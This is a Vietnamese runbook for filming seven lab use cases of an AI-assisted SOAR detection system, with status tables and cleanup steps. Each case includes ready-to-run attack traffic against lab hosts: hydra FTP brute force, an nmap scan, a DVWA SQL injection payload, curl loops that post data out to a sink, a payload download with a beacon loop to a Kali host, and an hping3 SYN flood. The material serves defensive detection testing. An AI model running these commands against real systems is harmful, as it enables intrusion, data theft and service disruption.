# Sẵn sàng quay UC01–UC07 (bản cuối, 2026-12-24)

Thay cho `QUAY_UC01_UC07_READY.md` và bảng trạng thái trong `RUNBOOK_QUAY_USECASE.md`. Code đã deploy trên VM5: `a7d11e5`.

## 0. Kết luận

**READY để quay ở DRY-RUN**, sau khi preflight §2 đạt. Ba điều chưa bảo đảm:

1. **Token/ngày (TPD) còn lại: không rõ.** Header Groq chỉ cho request/ngày và token/phút. Lần kiểm 2026-12-23 19:30Z: 200, RPD còn 99/100, TPM 7912/8000, request 88 token. Không có lần gọi LLM nào từ 12-21 07:51Z đến lúc kiểm (theo audit VM5), nên nhiều khả năng đã hồi, nhưng đây là suy đoán.
2. **Chưa chạy lại trọn 7 UC sau các sửa hôm nay** (theo yêu cầu, giữ quota). Bằng chứng 7 UC là đợt 12-21; phần sửa mới kiểm bằng test tổng hợp (612 đạt) và traffic lành tính.
3. **Nút của UC02 không chắc xuất hiện** (AI đề xuất chặn khoảng nửa số lần).

**NOT READY** để: quay chặn thật UC05 (chưa chứng minh LIVE), nói "đạt toàn bộ spec", hay đưa số đánh giá chất lượng AI (thiếu nhãn/điểm người, §6).

## 1. Đã sửa hôm nay (đều phát hiện trước khi quay)

| Lỗi | Hậu quả nếu không sửa | Sửa và bằng chứng |
|---|---|---|
| Chặn nhiễu **không có tác dụng** trên VM5: adapter ghi alert vào `pending_alerts` trước khi lọc | Mỗi `curl`/`http.server` vẫn ra Telegram và tốn token | `2a0dcec`. Test qua adapter thật (fail trước, pass sau). **Lab thật 12-23 19:29Z:** 2 curl VIC→Kali ⇒ 4 `alert_suppressed`, 0 bundle, 0 LLM, 0 Telegram |
| Beacon mất khi trước vòng lặp có 1 lần tải/kiểm tra lệch nhịp tới cùng cổng | UC07 đúng kịch bản "tải payload rồi beacon" không ra tin `c2` | `faa5fa4`: xét đoạn đuôi đều nhịp (vẫn ≥6 lần, CV ≤0.2). Test tổng hợp; đối chứng bất thường vẫn im |
| Bằng chứng beacon dừng ở 60 s sau kết nối đầu (lần 12-21 chỉ thấy 3 phiên) | AI/analyst không thấy chu kỳ | `2a0dcec`: cửa sổ phủ hết chuỗi, thêm `start_offsets_s`. Test tổng hợp |
| Thiếu `files.log` (spec UC03/UC07) | Bundle không có hash file | `a7d11e5`: item `zeek_files_log` (mime, cỡ, MD5/SHA1). **Lab thật:** VM5 đọc `files.log`, 6 bản ghi; **chưa thấy trong bundle của alert thật** |

Chặn nhiễu vẫn chỉ đúng SID 2034567/2034635/2034636 và chỉ khi cả hai đầu trong `10.10.10.0/24`. Đối chứng (test) vẫn báo: 2002383, 2018752, 7 heuristic Zeek, cùng SID ra ngoài lab, SID lân cận.

## 2. Preflight (chạy trong WSL tại thư mục dự án, ~3 phút)

```bash
bash scripts/lab_preflight.sh
ssh lab-vm5-ai-soar 'systemctl is-active soar-app; ls /etc/systemd/system/soar-app.service.d 2>/dev/null; journalctl -u soar-app -b -o cat | grep "executor=" | tail -1; ip neigh show 192.168.17.2'
ssh lab-ubuntu22 'sudo iptables -S | grep -cE "SOAR-ACT|UC05"; systemctl is-active vsftpd apache2 mariadb; id uc03tmp'
ssh lab-kali 'ss -ltn | grep -E ":(8000|8080) "'
ssh lab-vm5-ai-soar 'sudo -u soar /opt/soar/app/.venv/bin/python -B /opt/soar/app/scripts/check_groq_quota.py'
```

Đạt khi: 4 máy OK; `active`, không có drop-in, `executor=DRY-RUN`, gateway `REACHABLE`; đếm rule `0`, ba dịch vụ `active`, `no such user`; Kali không in dòng nào; `status 200`. Chạy lệnh quota **một lần**.

Gateway `FAILED` hoặc VM mất Internet ⇒ NAT VMnet8 treo: trên Windows (Admin) restart **VMware NAT Service** và **VMnetDHCP** (`data/orca/fix_nat.ps1`). Đó là lỗi mạng, không phải hạn mức.

Cửa sổ theo dõi (mở riêng, chỉ đọc):

```bash
ssh -t lab-vm5-ai-soar "sudo -u soar tail -n0 -F /var/log/soar/audit.jsonl | grep --line-buffered -E 'bundle_built|triage_|telegram_delivered|llm'"
```

### Dừng khi hết hạn mức

Tin Telegram ghi **⚠️ LUẬT dự phòng**, hoặc audit có `triage_fallback` kèm `429`/`hết hạn mức`: **ngừng sinh traffic**, không chạy lại UC, không đổi model/tài khoản. Service tự nghỉ theo `Retry-After`. Cảnh quay đó dùng được làm minh chứng fallback, không được gọi là AI.

## 3. Lịch quay (≈45 phút)

| Bắt đầu | UC | Tin Telegram dự kiến sau khi traffic xong |
|---|---|---|
| T+0 | UC02 | ~6 phút; có thể thêm 1 tin heuristic FTP ~11 phút |
| T+3 | UC01 | ~11 phút |
| T+6 | UC04 | ~11 phút |
| T+9 | UC03 (cách UC02 ≥7 phút, tránh lẫn log hydra) | ~11 phút |
| T+12 | UC06 | ~11 phút |
| T+19 | UC07 (cách UC06 ≥7 phút) | `.bin` ~6 phút; beacon ~10–15 phút sau beacon cuối |
| T+26 | UC05, **chỉ khi bạn đang cầm điện thoại** | ~10 phút; hạn bấm 15 phút |

LLM được gọi cách nhau ≥60 s, nên tin dồn có thể trễ thêm vài phút. Ước tính 8–10 lần gọi, ~40–60 k token.

## 4. Lệnh từng UC

`[Kali]` = `ssh lab-kali` rồi gõ `bash`. `[VIC]` = `ssh lab-ubuntu22` rồi gõ `bash` (shell mặc định của Kali là zsh, chạy `bash` để tránh lỗi).

### UC02 brute-force FTP — `[Kali]`
```bash
seq -f 'sai%g' 1 40 > /tmp/ftp-sai.txt
hydra -l labuser -P /tmp/ftp-sai.txt -t 4 ftp://10.10.10.20
rm -f /tmp/ftp-sai.txt
```

### UC01 quét cổng — `[Kali]`
```bash
sudo nmap -sS -p 1-1024 -T4 --max-retries 1 10.10.10.20
```
Script demo của bạn (`scripts/demo/`) nhắm MS2 `10.10.10.30`: MS2 đang ping được nên chạy được, nhưng đợt kiểm chứng dùng VIC.

### UC04 SQL injection — `[Kali]`
```bash
J=$(mktemp); U=http://10.10.10.20/DVWA
T=$(curl -s -c $J -b $J $U/login.php | grep -oP "user_token' value='\K[0-9a-f]+")
curl -s -c $J -b $J -o /dev/null -d "username=admin&password=password&Login=Login&user_token=$T" $U/login.php
sed -i 's/\(\tsecurity\t\).*/\1low/' $J
curl -s -b $J -G $U/vulnerabilities/sqli/ --data-urlencode "id=1" --data-urlencode Submit=Submit | grep -oE "First name: [a-z]+"
curl -s -b $J -G $U/vulnerabilities/sqli/ --data-urlencode "id=1' UNION SELECT NULL,NULL-- -" --data-urlencode Submit=Submit -o /dev/null -w "%{http_code}\n"
rm -f $J
```
Dòng `id=1` là đối chứng lành tính (không được báo).

### UC03 lạm dụng FTP
`[VIC]` tạo tài khoản tạm (chép mật khẩu in ra):
```bash
P=$(openssl rand -hex 8); sudo useradd -m -s /bin/rbash uc03tmp && echo "uc03tmp:$P" | sudo chpasswd && echo $P
```
`[Kali]` (nhập mật khẩu khi được hỏi):
```bash
cat > /tmp/uc03.py <<'PY'
import ftplib, getpass, io, sys
up, down = int(sys.argv[1]), int(sys.argv[2])
f = ftplib.FTP("10.10.10.20", timeout=10)
f.login("uc03tmp", getpass.getpass("mat khau uc03tmp: "))
for n in range(up):
    print(f.storbinary(f"STOR demo{n}.txt", io.BytesIO(b"du lieu mau lanh tinh\n" * 20)))
for n in range(down):
    print(f.retrbinary("RETR demo0.txt", lambda b: None))
f.quit()
PY
python3 -I /tmp/uc03.py 2 3; rm -f /tmp/uc03.py
```
`[VIC]` xoá ngay: `sudo userdel -r uc03tmp`

### UC06 POST exfil
`[Kali]` sink chỉ đếm byte, không lưu (Ctrl+C khi xong):
```bash
cat > /tmp/uc06.py <<'PY'
from http.server import BaseHTTPRequestHandler, HTTPServer
class H(BaseHTTPRequestHandler):
    def do_POST(s):
        n = int(s.headers.get("Content-Length", 0)); s.rfile.read(n)
        print("received", n, "bytes (discarded)", flush=True); s.send_response(200); s.end_headers()
HTTPServer(("10.10.10.10", 8080), H).serve_forever()
PY
python3 -I /tmp/uc06.py
```
`[VIC]` dữ liệu ngẫu nhiên; 5 lần **liền nhau** (ngưỡng 3 trong cửa sổ 60 s cố định):
```bash
head -c 3000 /dev/urandom | base64 -w0 > /tmp/uc06.txt
for i in 1 2 3 4 5; do curl -sS -X POST --data-binary @/tmp/uc06.txt http://10.10.10.10:8080/upload; done; rm -f /tmp/uc06.txt
```
`[Kali]` sau Ctrl+C: `rm -f /tmp/uc06.py`

### UC07 tải file rồi beacon
`[Kali]` (Ctrl+C sau khi VIC chạy xong):
```bash
mkdir -p /tmp/uc07 && cd /tmp/uc07 && head -c 65536 /dev/urandom > payload.bin && md5sum payload.bin
python3 -I -m http.server 8000 --bind 10.10.10.10
```
`[VIC]` (~4 phút):
```bash
cd /tmp && curl -sS -o payload.bin http://10.10.10.10:8000/payload.bin && md5sum payload.bin; sleep 20
for i in $(seq 10); do curl -sS -o /dev/null http://10.10.10.10:8000/beacon; echo "beacon $i $(date +%T)"; sleep 20; done; rm -f payload.bin
```
**Không gọi thêm gì tới `:8000` sau vòng lặp** (và 10 phút trước đó): một kết nối lệch nhịp ở cuối chuỗi làm heuristic không báo. `[Kali]` sau Ctrl+C: `rm -rf /tmp/uc07`

### UC05 SYN flood (làm cuối)
`[VIC]`
```bash
sudo iptables -I INPUT 1 -i ens38 -s 10.10.10.10 -p tcp --dport 9999 -m comment --comment UC05-TEST -j DROP
```
`[Kali]` (~8 s, đúng 16 000 gói):
```bash
sudo hping3 -S -p 9999 -i u500 -c 16000 10.10.10.20
```
`[VIC]` gỡ ngay:
```bash
sudo iptables -D INPUT -i ens38 -s 10.10.10.10 -p tcp --dport 9999 -m comment --comment UC05-TEST -j DROP; sudo iptables -S
```
Bạn tự bấm ✅ Duyệt (DRY-RUN: không áp rule) hoặc ⛔ Từ chối trong 15 phút. Không ai khác bấm thay.

### Cảnh chặn thật (tuỳ chọn, chỉ UC02, chỉ khi bạn ngồi tại máy)
Đã chứng minh 2026-12-19 (duyệt → chặn → restart → tự gỡ). Làm theo `CHECKLIST_CUOI.md` mục E, xong **phải** `sudo systemctl revert soar-app && sudo systemctl restart soar-app` và thấy lại `DRY-RUN`.

### Dọn sau cùng
Chạy lại 3 lệnh giữa của §2: 0 rule, `no such user`, không còn cổng 8000/8080, `DRY-RUN`.

## 5. Trạng thái từng UC

Nguồn đợt 12-21: `UC01_UC07_LAB_VALIDATION.md` (audit VM5, bảng `bundles`). "LLM" = `triage_ok`; "luật" = `triage_fallback`.

| UC | Nguồn phát hiện | Bằng chứng trong bundle | AI (12-21) | Telegram | Policy / nút | Còn thiếu |
|---|---|---|---|---|---|---|
| 01 | Zeek `port_scan` (SO không có rule) | conn summary, PCAP cắt | LLM `recon` | đã giao 06:48:41 | không có (đúng spec) | KB chưa có mục recon (0 trích dẫn) |
| 02 | Suricata 2002383 | alert, conn, ftp, PCAP | LLM `brute-force-ftp` | đã giao 06:18:04 | PCY-CONTAIN-FTP-BRUTE; LIVE đã chứng minh 12-19 | nút phụ thuộc AI đề xuất |
| 03 | Zeek `ftp_xfer` | ftp.log, conn, PCAP cắt; **+files.log (mới)** | LLM `ftp-abuse` | đã giao 07:09:19 | không | host log; files.log chưa thấy trong alert thật |
| 04 | Zeek `http_sqli` (ET không bắt) | http.log, conn, PCAP | LLM `sqli` | đã giao 07:07:55 | không (spec: tuỳ chọn) | chưa phân biệt thử/thành công bằng log lỗi DB |
| 05 | Zeek `conn_s0` | conn summary + mẫu S0, PCAP | **luật** (429) `dos`; LLM đạt 4/4 ngày 12-19 (fixture) | đã giao 07:24:52 | PCY-CONTAIN-DOS; bạn bấm Từ chối | Duyệt/LIVE chưa chứng minh |
| 06 | Zeek `http_post` | http.log, conn, PCAP cắt | LLM `unknown` (cần giải mã PCAP, đúng spec) | đã giao 07:11:07 | không (đúng spec) | — |
| 07 | Suricata 2018752 + Zeek `beacon` | alert, conn (+chu kỳ, mới), files.log (mới), PCAP | LLM `c2` ×2, luật ×2; lần chạy lại: luật (hết TPD) | đã giao 07:51:17 | không có policy | **bản sửa chưa chạy trên alert thật**; host log; cách ly mô phỏng |

## 6. Khoảng hở so với spec và việc của người

Kỹ thuật, chưa làm:
- Host log (Elastic Agent) cho UC07/UC03: SOAR không đọc.
- Trích xuất file (Strelka) để lấy nội dung: không làm; chỉ có hash.
- Rule Suricata riêng cho scan/SQLi/DoS trên SO: không có quyền root SO, dùng heuristic Zeek phía SOAR.
- LIVE: UC05 Duyệt, ↩️ Gỡ chặn, 🧹 Đã xử lý chưa kiểm.

Cần bạn (hoặc người chấm), không ai làm thay: baseline thủ công, nhãn chuẩn, ≥2 người chấm, giá token (`data/eval/final-20261221`, cách làm ở `RUNBOOK_QUAY_USECASE.md`). Trước khi quay: bấm thử được Telegram (điện thoại đăng nhập đúng tài khoản analyst, bật thông báo).

Không chạy thêm bộ đánh giá nào trước khi quay xong.
